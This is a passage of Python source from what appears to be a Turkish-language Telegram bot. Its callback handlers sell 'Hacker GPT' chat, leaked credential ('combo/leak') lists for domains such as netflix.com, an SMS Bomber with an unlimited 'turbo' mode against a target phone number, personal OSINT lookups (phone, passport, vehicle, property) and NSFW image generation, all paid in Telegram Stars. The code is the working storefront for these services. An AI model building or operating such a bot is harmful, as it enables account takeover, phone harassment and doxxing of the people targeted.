                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                USER_STATES[uid] = {"action": "hackergpt_chat"}
                m = bot_instance.send_message(call.message.chat.id, "💀 <b>Hacker GPT</b>\nYaz:", parse_mode="HTML")
                register_step(bot_instance, m, lambda m: _process_hackergpt(m, bot_instance))
                return
            if data == "hackergpt_continue":
                clear_user_flow(bot_instance, uid, call.message.chat.id)
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                USER_STATES[uid] = {"action": "hackergpt_chat"}
                m = bot_instance.send_message(call.message.chat.id, "💬 Yaz:")
                register_step(bot_instance, m, lambda m: _process_hackergpt(m, bot_instance))
                return
            if data == "hackergpt_end":
                clear_user_flow(bot_instance, uid, call.message.chat.id)
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                bot_instance.send_message(call.message.chat.id, "Sohbet kapandi.")
                return
            if data == "tool_3dlogo":
                clear_user_flow(bot_instance, uid, call.message.chat.id)
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                USER_STATES[uid] = {"action": "ai_3dlogo"}
                m = bot_instance.send_message(call.message.chat.id, "🎨 Prompt yaz:")
                register_step(bot_instance, m, lambda m: _process_3dlogo(m, bot_instance))
                return
            if data == "tool_aivideo":
                clear_user_flow(bot_instance, uid, call.message.chat.id)
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                USER_STATES[uid] = {"action": "ai_video"}
                m = bot_instance.send_message(call.message.chat.id, "🎬 Prompt yaz:")
                register_step(bot_instance, m, lambda m: _process_aivideo(m, bot_instance))
                return
            if data == "buy_premium":
                if is_premium(uid):
                    try: bot_instance.answer_callback_query(call.id, "⭐ Zaten Premium sahibisiniz!", show_alert=True)
                    except: pass
                    return
                prices = [LabeledPrice(label="⭐ Premium Üyelik", amount=PREMIUM_PRICE)]
                bot_instance.send_invoice(call.message.chat.id, title="Premium Üyelik",
                    description="Sınırsız Hotmail + Capture + Keyword + TG-ID",
                    invoice_payload="premium", provider_token="", currency="XTR", prices=prices)
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                return
            if data == "buy_osint":
                if is_premium_osint(uid):
                    try: bot_instance.answer_callback_query(call.id, "🌍 Zaten OSINT Premium sahibisiniz!", show_alert=True)
                    except: pass
                    return
                prices = [LabeledPrice(label="🌍 OSINT Premium", amount=OSINT_PRICE)]
                bot_instance.send_invoice(call.message.chat.id, title="OSINT Premium",
                    description="LeakSights OSINT - 30+ Sorgu",
                    invoice_payload="osint", provider_token="", currency="XTR", prices=prices)
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                return
            if data == "buy_log":
                if is_premium_log(uid):
                    try: bot_instance.answer_callback_query(call.id, "📂 Zaten LOG Premium sahibisiniz!", show_alert=True)
                    except: pass
                    return
                prices = [LabeledPrice(label="📂 LOG Premium", amount=LOG_PRICE)]
                bot_instance.send_invoice(
                    call.message.chat.id,
                    title="LOG Premium",
                    description="Sınırsız domain log çekme — 2025 & 2026 verileri",
                    invoice_payload="log",
                    provider_token="",
                    currency="XTR",
                    prices=prices
                )
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                return
            # ═══ 📂 LOG ÇEKME ═══
            if data == "ref_panel" or data.startswith("ref_panel_"):
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                svc = "log"
                if data.startswith("ref_panel_"):
                    svc = data.replace("ref_panel_", "", 1) or "log"
                if svc not in ("log", "sx", "sms"):
                    svc = "log"
                txt = referral_panel_text(uid, bot_instance, svc)
                mk = InlineKeyboardMarkup(row_width=1)
                mk.add(_btn("Yenile", f"ref_panel_{svc}", icon="refresh"))
                if svc == "log":
                    mk.add(_btn("Log Çekme", "tool_log", icon="log"))
                elif svc == "sx":
                    mk.add(_btn("SearchX", "menu_lmnx", icon="search"))
                else:
                    mk.add(_btn("SMS Bomber", "tool_smsbomb", icon="sms"))
                    if not is_premium_sms(uid) or (db_get(uid, "premium_sms_until") or "") not in ("lifetime", "omur", "∞"):
                        mk.add(_btn(f"SMS Sınırsız — {SMS_PRICE}", "buy_sms", icon="sms"))
                mk.add(_btn("Araçlar", "goto_tools", icon="tools"))
                try:
                    bot_instance.edit_message_text(
                        txt, call.message.chat.id, call.message.message_id,
                        reply_markup=mk, parse_mode="HTML"
                    )
                except Exception:
                    bot_instance.send_message(call.message.chat.id, txt, reply_markup=mk, parse_mode="HTML")
                return
            if data == "buy_sms":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                if is_premium_sms(uid) and (db_get(uid, "premium_sms_until") or "") in ("lifetime", "omur", "∞", ""):
                    # empty until with flag might mean lifetime after set
                    until = db_get(uid, "premium_sms_until") or ""
                    if until in ("lifetime", "omur", "∞") or (until == "" and _as_int_flag(db_get(uid, "is_premium_sms"))):
                        try:
                            bot_instance.answer_callback_query(call.id, "Zaten sınırsız SMS var!", show_alert=True)
                        except Exception:
                            pass
                        return
                try:
                    bot_instance.send_invoice(
                        chat_id=call.message.chat.id,
                        title="💣 SMS Bomber Sınırsız",
                        description="SMS Bomber sınırsız kullanım",
                        invoice_payload="sms_unlimited",
                        provider_token="",
                        currency="XTR",
                        prices=[LabeledPrice(label="SMS Sinirsiz", amount=SMS_PRICE)],
                    )
                except Exception as e:
                    try:
                        bot_instance.answer_callback_query(call.id, str(e)[:180], show_alert=True)
                    except Exception:
                        pass
                return
            if data == "tool_sitecopy":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                clear_user_flow(bot_instance, uid, call.message.chat.id)
                m = bot_instance.send_message(
                    call.message.chat.id,
                    "🌐 <b>Site Copy</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    "Domain / site URL yaz:\n\n"
                    "📌 Örnek: <code>https://ornek.com</code>\n"
                    "📌 Örnek: <code>ornek.com</code>\n\n"
                    "📦 HTML · CSS · JS · resim vb. indirilir\n"
                    "📁 Sonuç <b>ZIP</b> olarak gelir\n\n"
                    "⚠️ Limit: max derinlik 3 · max 60 dosya · 25MB\n"
                    "İptal: <code>iptal</code>",
                    parse_mode="HTML"
                )
                register_step(bot_instance, m, lambda m: _process_sitecopy(m, bot_instance))
                return

            if data == "tool_log":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                durum = get_log_limit_text(uid)
                txt = (
                    f"📂 <b>LOG ÇEKME</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    f"📊 Hak durumun: <b>{durum}</b>\n\n"
                    f"🌐 Domain girerek log (combo/leak) çek.\n"
                    f"📄 Sonuç <b>TXT dosyası</b> olarak gelir.\n\n"
                    f"📌 <b>Örnek domain:</b>\n"
                    f"• <code>netflix.com</code>\n"
                    f"• <code>instagram.com</code>\n"
                    f"• <code>spotify.com</code>\n\n"
                    f"🆓 Free: <b>{LOG_FREE_LIMIT} hak</b> · max <b>{LOG_FREE_MAX}</b> satır\n"
                    f"⭐ LOG Premium ({LOG_PRICE}⭐): <b>Sınırsız</b>\n\n"
                    f"📅 <i>Veritabanı 2025 ve 2026 kayıtlarını içerir.</i>"
                )
                try:
                    bot_instance.edit_message_text(txt, call.message.chat.id, call.message.message_id,
                                                   reply_markup=log_kb(uid), parse_mode="HTML")
                except:
                    bot_instance.send_message(call.message.chat.id, txt, reply_markup=log_kb(uid), parse_mode="HTML")
                return
            
            if data == "log_api_menu":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                cur = log_api_pref(uid)
                txt = (
                    "⚙️ <b>LOG API SEÇİMİ</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    f"📌 Aktif: <b>{log_api_name(cur)}</b>\n\n"
                    "• <b>Otomatik</b> — her iki API birden\n"
                    "• <b>VIP Log</b>\n"
                    "• <b>LogCuyum</b>\n\n"
                    "Kaynağı seç, sonra domain yaz."
                )
                try:
                    bot_instance.edit_message_text(
                        txt, call.message.chat.id, call.message.message_id,
                        reply_markup=log_api_kb(uid), parse_mode="HTML",
                    )
                except Exception:
                    bot_instance.send_message(
                        call.message.chat.id, txt, reply_markup=log_api_kb(uid), parse_mode="HTML",
                    )
                return

            if data.startswith("setlogapi_"):
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                key = data.replace("setlogapi_", "", 1).strip().lower()
                if key not in ("auto", "vip", "cuyum"):
                    key = "auto"
                set_log_api_pref(uid, key)
                try:
                    bot_instance.answer_callback_query(call.id, f"✅ {log_api_name(key)}", show_alert=False)
                except Exception:
                    pass
                txt = (
                    "⚙️ <b>LOG API SEÇİMİ</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    f"✅ Aktif: <b>{log_api_name(key)}</b>\n\n"
                    "Domain log çekmeye dönebilirsin."
                )
                try:
                    bot_instance.edit_message_text(
                        txt, call.message.chat.id, call.message.message_id,
                        reply_markup=log_api_kb(uid), parse_mode="HTML",
                    )
                except Exception:
                    bot_instance.send_message(
                        call.message.chat.id, txt, reply_markup=log_api_kb(uid), parse_mode="HTML",
                    )
                return

            if data == "log_search":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                allowed, _ = can_use_log(uid)
                if not allowed:
                    bot_instance.send_message(
                        call.message.chat.id,
                        f"❌ <b>Log hakkınız kalmadı!</b>\n⭐ Premium için butona bas:",
                        reply_markup=log_kb(uid), parse_mode="HTML"
                    )
                    return
                m = bot_instance.send_message(
                    call.message.chat.id,
                    "📂 <b>Log Çekme</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    "Domain adını yaz:\n\n"
                    "📌 Örnek: <code>netflix.com</code>",
                    parse_mode="HTML"
                )
                register_step(bot_instance, m, lambda m: log_process(m, bot_instance))
                return
            # ═══ 🆔 TG-ID CALLBACK'LERİ ═══
            if data == "tool_tgid":
                try:
                    bot_instance.answer_callback_query(call.id, "Bu servis kaldırıldı", show_alert=True)
                except Exception:
                    pass
                bot_instance.send_message(
                    call.message.chat.id,
                    "❌ <b>Bu servis kaldırıldı.</b>\n"
                    "Telegram OSINT ve Telegram ID sorgu artık aktif değil.\n\n"
                    "🛠 Araçlar menüsünden diğer servisleri kullanabilirsin.",
                    reply_markup=tools_kb(uid),
                    parse_mode="HTML",
                )
                return
            # ═══ Telegram OSINT (Mobius API) ═══
            if data == "tool_mobius":
                try:
                    bot_instance.answer_callback_query(call.id, "Bu servis kaldırıldı", show_alert=True)
                except Exception:
                    pass
                bot_instance.send_message(
                    call.message.chat.id,
                    "❌ <b>Bu servis kaldırıldı.</b>\n"
                    "Telegram OSINT ve Telegram ID sorgu artık aktif değil.\n\n"
                    "🛠 Araçlar menüsünden diğer servisleri kullanabilirsin.",
                    reply_markup=tools_kb(uid),
                    parse_mode="HTML",
                )
                return
            # Kaldırılan servis alt menüleri
            if data.startswith("mobius_") or data.startswith("tgid_") or data.startswith("mobius_t_"):
                try:
                    bot_instance.answer_callback_query(call.id, "Bu servis kaldırıldı", show_alert=True)
                except Exception:
                    pass
                bot_instance.send_message(
                    call.message.chat.id,
                    "❌ <b>Bu servis kaldırıldı.</b>\nTelegram OSINT / Telegram ID artık yok.",
                    reply_markup=tools_kb(uid),
                    parse_mode="HTML",
                )
                return

            if data == "mobius_search":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                allowed, _ = mobius_can_query(uid)
                if not allowed:
                    bot_instance.send_message(
                        call.message.chat.id,
                        mobius_no_balance_text(uid),
                        reply_markup=mobius_packages_kb(),
                        parse_mode="HTML",
                    )
                    return
                txt = (
                    "🔍 <b>Cyber Search OSINT</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    "Servis seç — sonuç <b>HTML rapor</b> olarak gelir.\n\n"
                    "🕵️ Kişisel · 📲 Telefon · 📧 E-posta\n"
                    "🚘 Araç · 💬 VK · 🎵 Sosyal\n"
                    "📟 Telegram · 📄 Pasaport / SNILS / INN\n"
                    "🌐 Domain/IP · 🏚 Gayrimenkul · 🏢 Tüzel\n"
                    "🔍 Otomatik"
                )
                try:
                    bot_instance.edit_message_text(
                        txt, call.message.chat.id, call.message.message_id,
                        reply_markup=mobius_type_kb(), parse_mode="HTML",
                    )
                except Exception:
                    bot_instance.send_message(
                        call.message.chat.id, txt,
                        reply_markup=mobius_type_kb(), parse_mode="HTML",
                    )
                return

            if data.startswith("mobius_t_"):
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                st = data.replace("mobius_t_", "", 1) or "auto"
                tip = _MOBIUS_TYPE_LABEL.get(st, st)
                allowed, _ = mobius_can_query(uid)
                if not allowed:
                    bot_instance.send_message(
                        call.message.chat.id,
                        mobius_no_balance_text(uid),
                        reply_markup=mobius_packages_kb(),
                        parse_mode="HTML",
                    )
                    return
                prompt = _MOBIUS_PROMPTS.get(st) or _MOBIUS_PROMPTS.get("auto")
                m = bot_instance.send_message(
                    call.message.chat.id,
                    prompt,
                    parse_mode="HTML",
                )
                _st = st
                def _mobius_step(mm, _stype=_st):
                    _process_mobius_search(mm, bot_instance, search_type=_stype)
                try:
                    register_step(bot_instance, m, _mobius_step)
                except Exception:
                    bot_instance.register_next_step_handler(m, _mobius_step)
                return


            if data == "mobius_packages":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                bal = mobius_get_balance(uid)
                txt = (
                    "💎 <b>TELEGRAM OSINT PAKETLERİ</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━\n"
                    f"💰 Bakiye: <b>{bal}</b>\n\n"
                    f"• {MOBIUS_PACKAGE_15} sorgu → <b>{MOBIUS_PRICE_15}⭐</b>\n"
                    f"• {MOBIUS_PACKAGE_75} sorgu → <b>{MOBIUS_PRICE_75}⭐</b>\n"
                    f"• {MOBIUS_PACKAGE_300} sorgu → <b>{MOBIUS_PRICE_300}⭐</b>\n"
                    f"• {MOBIUS_PACKAGE_1000} sorgu → <b>{MOBIUS_PRICE_1000}⭐</b>"
                )
                try:
                    bot_instance.edit_message_text(
                        txt, call.message.chat.id, call.message.message_id,
                        reply_markup=mobius_packages_kb(), parse_mode="HTML",
                    )
                except Exception:
                    bot_instance.send_message(
                        call.message.chat.id, txt,
                        reply_markup=mobius_packages_kb(), parse_mode="HTML",
                    )
                return

            if data == "mobius_stats":
                try:
                    bot_instance.answer_callback_query(call.id)
                except Exception:
                    pass
                free_used = mobius_get_free_used(uid)
                free_left = max(0, MOBIUS_FREE_LIMIT - free_used)
                bal = mobius_get_balance(uid)
                total = mobius_get_total(uid)
                txt = (
                    "📊 <b>TELEGRAM OSINT İSTATİSTİK</b>\n"
                    f"🔍 Toplam: <b>{total}</b>\n"
                    f"🆓 Free: <b>{free_used}</b>/{MOBIUS_FREE_LIMIT} (kalan {free_left})\n"
                    f"💰 Bakiye: <b>{bal}</b>"
                )
                if uid == ADMIN_ID:
                    txt += "\n👑 Admin — Sınırsız"
                bot_instance.send_message(call.message.chat.id, txt, parse_mode="HTML")
                return

            if data == "tgid_search":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                m = bot_instance.send_message(call.message.chat.id,
                    "🔍 <b>Telegram ID Sorgu</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    "Username veya sayısal ID yaz:\n\n"
                    "📌 <b>Örnekler:</b>\n• <code>@durov</code>\n• <code>durov</code>\n• <code>5165347769</code>\n\n"
                    "📡 Kaynak: Sherlock\n"
                    "<i>İptal için: iptal</i>",
                    parse_mode="HTML")
                register_step(bot_instance, m, lambda m: tgid_process_search(m, bot_instance))
                return
            if data == "tgid_packages":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                txt = (f"💎 <b>BAKİYE PAKETLERİ</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                       f"Aşağıdan paket seç, Telegram Stars ile öde.\n\n"
                       f"• <b>{TGID_PACKAGE_25} Sorgu</b> → {TGID_PRICE_25} ⭐\n"
                       f"• <b>{TGID_PACKAGE_50} Sorgu</b> → {TGID_PRICE_50} ⭐\n"
                       f"• <b>{TGID_PACKAGE_100} Sorgu</b> → {TGID_PRICE_100} ⭐")
                try: bot_instance.edit_message_text(txt, call.message.chat.id, call.message.message_id, reply_markup=tgid_packages_kb(), parse_mode="HTML")
                except: bot_instance.send_message(call.message.chat.id, txt, reply_markup=tgid_packages_kb(), parse_mode="HTML")
                return
            if data == "tgid_my_stats":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                tgid_show_my_stats(call.message.chat.id, uid, bot_instance)
                return
            if data.startswith("tgid_buy_"):
                pkg_num = data.replace("tgid_buy_", "")
                pkg_map = {"25":(TGID_PACKAGE_25,TGID_PRICE_25,"25 Sorgu"),
                           "50":(TGID_PACKAGE_50,TGID_PRICE_50,"50 Sorgu"),
                           "100":(TGID_PACKAGE_100,TGID_PRICE_100,"100 Sorgu")}
                if pkg_num not in pkg_map:
                    try: bot_instance.answer_callback_query(call.id, "❌ Geçersiz paket!", show_alert=True)
                    except: pass
                    return
                qty, stars, label = pkg_map[pkg_num]
                prices = [LabeledPrice(label=label, amount=stars)]
                try:
                    bot_instance.send_invoice(chat_id=call.message.chat.id, title=f"💎 {label}",
                        description=f"{qty} adet Telegram ID sorgu hakkı",
                        invoice_payload=f"tgid_{pkg_num}", provider_token="", currency="XTR", prices=prices)
                    bot_instance.answer_callback_query(call.id, "✅ Fatura gönderildi!")
                except Exception as e:
                    bot_instance.answer_callback_query(call.id, f"❌ Hata: {e}", show_alert=True)
                return
            # ── 🎨 AI IMAGE GENERATOR ──
            if data == "tool_accid":
                # Account ID, Telegram ID servisine birlestirildi
                try: bot_instance.answer_callback_query(call.id, "Telegram ID Sorgu'ya yönlendirildi")
                except: pass
                data = "tool_tgid"
                free_left = max(0, TGID_FREE_LIMIT - tgid_get_free_used(uid))
                balance = tgid_get_balance(uid)
                if uid == ADMIN_ID: durum = "👑 Admin — Sınırsız"
                elif is_premium(uid): durum = "⭐ Premium — Sınırsız"
                else: durum = f"🆓 Free: {free_left}/{TGID_FREE_LIMIT}  |  💰 Bakiye: {balance}"
                txt = (f"🆔 <b>TELEGRAM ID SORGU</b>\n━━━━━━━━━━━━━━━━━━━━━\n📊 {durum}\n\n"
                       f"🔍 Username veya sayısal ID yaz.\n"
                       f"📡 Kaynak: <b>Sherlock</b>\n\n"
                       f"📌 Örnek: <code>@durov</code> / <code>777000</code>\n\n"
                       f"🆓 Free: <b>1 hak</b> — bitince paket al.")
                try: bot_instance.edit_message_text(txt, call.message.chat.id, call.message.message_id, reply_markup=tgid_kb(uid), parse_mode="HTML")
                except: bot_instance.send_message(call.message.chat.id, txt, reply_markup=tgid_kb(uid), parse_mode="HTML")
                return

            if data == "accid_search":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                m = bot_instance.send_message(call.message.chat.id,
                    "🔍 <b>Telegram ID / Account ID</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    "Username veya ID yaz:\n\n"
                    "📌 <code>@durov</code> · <code>777000</code>\n"
                    "<i>İptal: iptal</i>",
                    parse_mode="HTML")
                register_step(bot_instance, m, lambda m: tgid_process_search(m, bot_instance))
                return
            if data == "__accid_search_disabled__":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                m = bot_instance.send_message(call.message.chat.id, "🔍 <b>Account ID gir:</b>\n<i>İptal için <code>iptal</code></i>", parse_mode="HTML")
                register_step(bot_instance, m, lambda m: _process_accid_search(m, bot_instance))
                return

            if data == "accid_packages":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                txt = (f"💎 <b>TELEGRAM ID PAKETLERİ</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                       f"• <b>{TGID_PACKAGE_25} Sorgu</b> → {TGID_PRICE_25} ⭐\n"
                       f"• <b>{TGID_PACKAGE_50} Sorgu</b> → {TGID_PRICE_50} ⭐\n"
                       f"• <b>{TGID_PACKAGE_100} Sorgu</b> → {TGID_PRICE_100} ⭐")
                try: bot_instance.edit_message_text(txt, call.message.chat.id, call.message.message_id, reply_markup=tgid_packages_kb(), parse_mode="HTML")
                except: bot_instance.send_message(call.message.chat.id, txt, reply_markup=tgid_packages_kb(), parse_mode="HTML")
                return
            if data == "__accid_packages_disabled__":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                txt = f"💎 <b>ACCOUNT ID PAKETLERİ</b>\n\n• <b>25 Sorgu</b> → {ACCID_PRICE_25} ⭐\n• <b>45 Sorgu</b> → {ACCID_PRICE_45} ⭐\n• <b>95 Sorgu</b> → {ACCID_PRICE_95} ⭐"
                try: bot_instance.edit_message_text(txt, call.message.chat.id, call.message.message_id, reply_markup=accid_packages_kb(), parse_mode="HTML")
                except: bot_instance.send_message(call.message.chat.id, txt, reply_markup=accid_packages_kb(), parse_mode="HTML")
                return

            if data == "accid_my_stats":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                free_used = accid_get_free_used(uid); free_left = max(0, ACCID_FREE_LIMIT - free_used)
                balance = accid_get_balance(uid); total = accid_get_total(uid)
                txt = f"📊 <b>ACCOUNT ID İSTATİSTİKLERİN</b>\n🔍 Toplam: <b>{total}</b>\n🆓 Free kullanılan: <b>{free_used}</b>/{ACCID_FREE_LIMIT}\n🆓 Free kalan: <b>{free_left}</b>\n💰 Bakiye: <b>{balance}</b>"
                if uid == ADMIN_ID: txt += "\n👑 Admin — Sınırsız"
                bot_instance.send_message(call.message.chat.id, txt, parse_mode="HTML")
                return

            if data.startswith("accid_buy_"):
                pkg = data.replace("accid_buy_", "")
                pkg_map = {"25":(ACCID_PACKAGE_25,ACCID_PRICE_25,"25 Sorgu"),"45":(ACCID_PACKAGE_45,ACCID_PRICE_45,"45 Sorgu"),"95":(ACCID_PACKAGE_95,ACCID_PRICE_95,"95 Sorgu")}
                if pkg not in pkg_map:
                    try: bot_instance.answer_callback_query(call.id, "❌ Geçersiz!", show_alert=True)
                    except: pass
                    return
                qty, stars, label = pkg_map[pkg]
                prices = [LabeledPrice(label=label, amount=stars)]
                try:
                    bot_instance.send_invoice(chat_id=call.message.chat.id, title=f"🆔 {label}",
                        description=f"{qty} Account ID sorgu", invoice_payload=f"accid_{pkg}",
                        provider_token="", currency="XTR", prices=prices)
                    bot_instance.answer_callback_query(call.id, "✅ Fatura!")
                except Exception as e:
                    bot_instance.answer_callback_query(call.id, f"❌ {e}", show_alert=True)
                return


            if data == "tool_aiimg":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                free_left = max(0, AIIMG_FREE_LIMIT - aiimg_get_free_used(uid))
                balance = aiimg_get_balance(uid)
                if uid == ADMIN_ID:
                    durum = "👑 Admin — Sınırsız"
                else:
                    durum = f"🆓 Free: {free_left}/{AIIMG_FREE_LIMIT}  |  💰 Bakiye: {balance}"
                txt = (
                    f"🎨 <b>AI IMAGE GENERATOR</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    f"📊 {durum}\n\n"
                    f"🇬🇧 <b>Prompt'u İngilizce yaz!</b>\n\n"
                    f"<b>Örnek Promptlar:</b>\n"
                    f"• <code>beautiful woman in red dress, cinematic lighting, 8k</code>\n"
                    f"• <code>cyberpunk city at night, neon lights, rain</code>\n"
                    f"• <code>fantasy warrior with sword, epic, detailed armor</code>\n\n"
                    f"🔥 +18 için ayrı butona bas.\n"
                    f"💎 Hak bitince yıldız ile paket al."
                )
                try:
                    bot_instance.edit_message_text(txt, call.message.chat.id, call.message.message_id,
                                                   reply_markup=aiimg_kb(uid), parse_mode="HTML")
                except:
                    bot_instance.send_message(call.message.chat.id, txt, reply_markup=aiimg_kb(uid), parse_mode="HTML")
                return
            if data == "aiimg_normal":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                m = bot_instance.send_message(call.message.chat.id,
                    "🎨 <b>Normal AI Image</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    "İngilizce prompt yaz:\n\n"
                    "📌 <b>Örnek:</b>\n<code>beautiful landscape, mountains, sunset, 8k detailed</code>",
                    parse_mode="HTML")
                register_step(bot_instance, m, lambda m: aiimg_process(m, bot_instance, is_nsfw=False))
                return
            if data == "aiimg_nsfw":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                m = bot_instance.send_message(call.message.chat.id,
                    "🔥 <b>+18 NSFW AI Image</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    "⚠️ Sadece yetişkin içerik!\nİngilizce prompt yaz:\n\n"
                    "📌 <b>Örnek:</b>\n<code>sexy woman, lingerie, bedroom, detailed</code>",
                    parse_mode="HTML")
                register_step(bot_instance, m, lambda m: aiimg_process(m, bot_instance, is_nsfw=True))
                return
            if data == "aiimg_packages":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                txt = (
                    f"💎 <b>AI IMAGE HAK PAKETLERİ</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    f"Telegram Stars ile öde, anında hak gelsin.\n\n"
                    f"• <b>10 Hak</b> → {AIIMG_PRICE_10} ⭐\n"
                    f"• <b>20 Hak</b> → {AIIMG_PRICE_20} ⭐\n"
                    f"• <b>30 Hak</b> → {AIIMG_PRICE_30} ⭐\n"
                    f"• <b>50 Hak</b> → {AIIMG_PRICE_50} ⭐\n"
                    f"• <b>100 Hak</b> → {AIIMG_PRICE_100} ⭐"
                )
                try:
                    bot_instance.edit_message_text(txt, call.message.chat.id, call.message.message_id,
                                                   reply_markup=aiimg_packages_kb(), parse_mode="HTML")
                except:
                    bot_instance.send_message(call.message.chat.id, txt, reply_markup=aiimg_packages_kb(), parse_mode="HTML")
                return
            if data == "aiimg_stats":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                free_used = aiimg_get_free_used(uid)
                free_left = max(0, AIIMG_FREE_LIMIT - free_used)
                balance = aiimg_get_balance(uid)
                total = aiimg_get_total(uid)
                txt = (
                    f"📊 <b>AI IMAGE İSTATİSTİKLERİN</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    f"🎨 Toplam üretim: <b>{total}</b>\n"
                    f"🆓 Free kullanılan: <b>{free_used}</b>/{AIIMG_FREE_LIMIT}\n"
                    f"🆓 Free kalan: <b>{free_left}</b>\n"
                    f"💰 Bakiye: <b>{balance}</b>\n"
                )
                if uid == ADMIN_ID:
                    txt += "\n👑 <b>Admin — Sınırsız</b>"
                bot_instance.send_message(call.message.chat.id, txt, parse_mode="HTML")
                return
            if data.startswith("aiimg_buy_"):
                pkg_num = data.replace("aiimg_buy_", "")
                pkg_map = {
                    "10": (AIIMG_PACKAGE_10, AIIMG_PRICE_10, "10 Hak"),
                    "20": (AIIMG_PACKAGE_20, AIIMG_PRICE_20, "20 Hak"),
                    "30": (AIIMG_PACKAGE_30, AIIMG_PRICE_30, "30 Hak"),
                    "50": (AIIMG_PACKAGE_50, AIIMG_PRICE_50, "50 Hak"),
                    "100": (AIIMG_PACKAGE_100, AIIMG_PRICE_100, "100 Hak"),
                }
                if pkg_num not in pkg_map:
                    try: bot_instance.answer_callback_query(call.id, "❌ Geçersiz paket!", show_alert=True)
                    except: pass
                    return
                qty, stars, label = pkg_map[pkg_num]
                prices = [LabeledPrice(label=label, amount=stars)]
                try:
                    bot_instance.send_invoice(
                        chat_id=call.message.chat.id,
                        title=f"🎨 {label}",
                        description=f"{qty} adet AI Image üretim hakkı",
                        invoice_payload=f"aiimg_{pkg_num}",
                        provider_token="",
                        currency="XTR",
                        prices=prices
                    )
                    bot_instance.answer_callback_query(call.id, "✅ Fatura gönderildi!")
                except Exception as e:
                    bot_instance.answer_callback_query(call.id, f"❌ Hata: {e}", show_alert=True)
                return
            if data == "tool_exif":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                bot_instance.send_message(call.message.chat.id,
                    "📸 <b>EXIF Metadata Okuyucu</b>\n" + "━" * 28 + "\n"
                    "Analiz etmek istediğin fotoğrafı gönder.", parse_mode="HTML")
                return
            if data == "tool_music":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                bot_instance.send_message(call.message.chat.id,
                    "🎵 **Müzik İndirici**\n━━━━━━━━━━━━━━━━━━━━━\n"
                    "📌 **Kullanım:**\n`/sarki Sanatçı Şarkı`\n📁 Format: `.mp3` / `.m4a`")
                return
            if data.startswith("sms_"):
                parts = data.split("_")
                mode = parts[1]; phone = parts[2]; mail = parts[3] if len(parts) > 3 else ""
                if mode == "normal":
                    m = bot_instance.send_message(call.message.chat.id,
                        f"⚡ **Normal Mod Seçildi**\n📱 Hedef: <code>{phone}</code>\n"
                        f"🔢 Limit gir (Sonsuz için 0):\n⏱ Aralık gir (saniye):\n"
                        f"Örnek: <code>50 2</code>")
                    register_step(bot_instance, m, lambda m: _sms_normal_settings(m, phone, mail, bot_instance))
                else:
                    _launch_sms_bomb(uid, phone, mail, "turbo", None, 0, bot_instance)
                    try: bot_instance.answer_callback_query(call.id, "🚀 Turbo mod başlatıldı!")
                    except: pass
                return
            if data == "tool_addbot":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                USER_STATES[uid] = {"action": "addbot"}
                bot_instance.send_message(
                    call.message.chat.id,
                    "🤖 <b>Bot Ekle</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    "Bot Token'ını gönder:\n\n"
                    "📌 Örnek:\n<code>8369544888:AAHxxxxxxxxxxxxxxxxxxxxxxx</code>\n\n"
                    "⚠️ Token BotFather'dan alınır.\n"
                    "Ana bot token'ı eklenemez.",
                    parse_mode="HTML"
                )
                return
            if data == "tool_php2py":
                try: bot_instance.answer_callback_query(call.id)
                except: pass
                USER_STATES[uid] = {"action": "php2py"}
                bot_instance.send_message(
                    call.message.chat.id,
                    "🐍 <b>PHP → Python Çevirici</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    "• <b>.php dosyası</b> gönder\n"
                    "• veya PHP kodunu <b>metin</b> olarak yaz\n\n"
